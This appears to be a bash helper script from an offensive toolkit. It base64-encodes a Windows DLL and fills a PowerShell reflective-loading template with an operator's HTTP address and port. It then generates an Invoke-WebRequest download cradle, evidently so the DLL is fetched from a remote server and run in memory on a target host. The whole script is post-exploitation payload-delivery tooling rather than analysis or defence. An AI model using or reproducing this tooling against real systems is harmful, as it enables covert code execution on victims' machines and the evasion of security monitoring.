#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

create_import_module_reflection() {
    local target_dll=$1
    if [[ ! -f "$target_dll" ]]; then
        echo "Target DLL $target_dll does not exist."
        return 1
    fi
    if [[ -z "$http_ip" || -z "$http_port" ]]; then
        echo "HTTP IP or port is not specified."
        return 1
    fi
    local target_base64="$target_dll.b64"
    base64 -w0 "$target_dll" > "$target_base64"
    cp "$SCRIPTDIR/../ps1/import_module_reflection.ps1" import_module_reflection.ps1
    sed -E -i "s/\{http_ip\}/$http_ip/g; s/\{http_port\}/$http_port/g; s/\{target_dll\}/$target_base64/g" import_module_reflection.ps1
    generate_iwr_cradle import_module_reflection.ps1

}

# Run windows binaries via Powershell reflection
run_windows_reflection_powershell() {
    echo "Running Windows binaries via Powershell reflection"
}